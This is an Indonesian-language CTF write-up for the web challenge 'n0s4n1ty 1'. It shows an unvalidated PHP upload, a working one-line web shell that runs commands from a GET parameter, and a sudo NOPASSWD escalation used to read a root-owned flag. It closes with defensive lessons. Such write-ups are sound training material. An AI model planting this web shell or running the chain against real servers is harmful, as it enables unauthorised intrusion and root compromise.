# 5. n0s4n1ty 1

| | |
|---|---|
| **Kategori** | Web Exploitation |
| **Level** | Easy |
| **Konsep** | Arbitrary file upload → RCE → privilege escalation |

## Ringkasan

Ini challenge paling panjang di set ini. Mulai dari upload file tanpa validasi,
naik ke remote command execution sebagai `www-data`, lalu privilege escalation
karena konfigurasi `sudo` yang terlalu longgar.

## Langkah

### 1. Baca challenge

![Deskripsi challenge](../assets/05-nosanity/01-challenge.png)

Hint-nya jelas banget: upload PHP script pendek yang mengeksekusi command dari
request parameter, lalu akses file itu di direktori `uploads/`. Hint lain
mengingatkan command jalan sebagai web-server user dan menyuruh cek `sudo -l`.

### 2. Tes eksekusi PHP

Upload `test.php`:

```php
<?php
echo "PHP_EXECUTION_TEST";
?>
```

Server membalas dengan path `uploads/test.php`. Saat dibuka, halaman menampilkan
`PHP_EXECUTION_TEST` — artinya PHP di direktori upload benar-benar dieksekusi.

![Tes PHP berhasil](../assets/05-nosanity/02-php-test.png)

### 3. Upload web shell

```php
<?php
if (isset($_GET['cmd'])) {
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
?>
```

Simpan sebagai `cmd.php`, upload, lalu akses:

```text
/uploads/cmd.php?cmd=id
```

Hasilnya `uid=33(www-data) gid=33(www-data) groups=33(www-data)`. Berarti kita
sudah punya RCE, tapi masih sebagai user web server.

![RCE sebagai www-data](../assets/05-nosanity/03-id-rce.png)

### 4. Enumerasi hak akses

Coba baca direktori root:

```text
/uploads/cmd.php?cmd=ls -la /root
```

Hasilnya **Permission denied**. Sesuai hint, lanjut cek konfigurasi sudo:

```text
/uploads/cmd.php?cmd=sudo -n -l
```

![Hasil sudo -l](../assets/05-nosanity/04-sudo.png)

Ternyata `www-data` punya aturan `NOPASSWD: ALL` — bisa menjalankan command apa pun
sebagai root tanpa password. Ini salah konfigurasi, bukan exploit kernel.

### 5. Baca flag

```text
/uploads/cmd.php?cmd=sudo -n cat /root/flag.txt
```

![Flag (disensor)](../assets/05-nosanity/05-root-flag.png)

Flag disensor di screenshot.

## Pelajaran

- Validasi ekstensi file upload itu wajib. Direktori upload juga jangan sampai bisa
  mengeksekusi script.
- `sudo` dengan `NOPASSWD: ALL` untuk user service = root gratis.
- RCE sebagai `www-data` sering cuma setengah jalan. Enumerasi privilege tetap
  perlu.
